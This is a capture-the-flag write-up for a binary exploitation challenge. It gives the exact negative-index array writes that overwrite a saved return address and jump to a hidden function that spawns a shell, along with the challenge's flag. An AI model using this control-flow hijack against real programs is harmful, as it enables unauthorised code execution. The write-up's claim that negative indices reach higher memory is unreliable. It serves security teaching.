# Hack Index – (Pwn / Binary Exploitation)

> **Note:** For the comprehensive theoretical guide, memory layout diagrams, and defense mechanics on array out-of-bounds exploits, see [05-Binary-Exploitation-Pwn/01-Array-Out-of-Bounds-and-Control-Hijack.md](../05-Binary-Exploitation-Pwn/01-Array-Out-of-Bounds-and-Control-Hijack.md).

---

## Challenge Description
> *"You can edit my array, but can you hack it?"*  
- **Category:** Pwn (Binary Exploitation)  
- **Environment:** Linux / Kali Linux  
- **Author:** Vedavalli ([cybersorceresspixie@gmail.com](mailto:cybersorceresspixie@gmail.com))

We are given a 32-bit ELF binary that allows editing an array at arbitrary indices. The task is to exploit out-of-bounds pointer writes to gain control of execution flow and invoke hidden functionality.

---

## Binary Analysis
Disassembling the binary in **GDB** revealed a hidden function named `shell()`:

```asm
Dump of assembler code for function shell:
   0x080491c2 <+0>:    push   %ebp
   0x080491c3 <+1>:    mov    %esp,%ebp
   0x080491c5 <+3>:    sub    $0x8,%esp
   0x080491c8 <+6>:    call   0x804933b <__x86.get_pc_thunk.ax>
   0x080491cd <+11>:   add    $0x2e22,%eax
   0x080491d2 <+16>:   sub    $0x8,%esp
   0x080491d5 <+19>:   lea    -0xff8(%eax),%edx
   0x080491db <+25>:   mov    %edx,(%esp)
   0x080491de <+28>:   call   0x8049060 <system@plt>
   0x080491e3 <+33>:   nop
   0x080491e4 <+34>:   leave  
   0x080491e5 <+35>:   ret
```

### Key Observations:
1. `shell()` invokes `system()` with a pointer to `/bin/sh`.
2. This function is unreferenced in the normal execution flow of `main()`.
3. If we overwrite the program's saved return address (`EIP`) on the stack frame with the entry address of `shell()`, the `ret` instruction will hijack control flow and spawn a shell.

---

## Exploitation Approach

### 1. Target Address Extraction
- From GDB: Entrypoint of `shell()` is `0x080491c2`.
- Convert hex address to decimal for numeric input:
  ```bash
  python3 -c "print(int('0x080491c2', 16))"
  # Output: 134517186
  ```

### 2. Arbitrary Array Out-of-Bounds (OOB) Write
- The binary accepts an arbitrary signed index (`int index`) and integer value (`int value`).
- In C, `buffer[index]` translates directly to pointer offset arithmetic `*(buffer + index)`.
- Passing negative indices (`-1`, `-2`) writes into higher stack memory offsets, targeting the saved `%ebp` and saved `%eip`.

### 3. Execution Trace
```bash
$ ./chall
Enter the index to write at: -2
Enter the value to write: 134517186
Current buffer: 1 2 3 4 5 6 7 8

Enter the index to write at: -1
Enter the value to write: 134517186
Current buffer: 1 2 3 4 5 6 7 8

# Execution hijacked directly to shell()!
$ cat flag.txt
flag{klKib5Bm0czV}
```

---

## Final Flag
```text
flag{klKib5Bm0czV}
```

---

## Lessons Learned
- Always check for uncalled "backdoor" functions (e.g., `shell()`, `win()`, `print_flag()`) in CTF binaries.
- Unvalidated signed array indices allow read/write primitives across the entire stack frame.
- Combining GDB symbol disassembly with offset calculation enables precise control-flow hijacking.
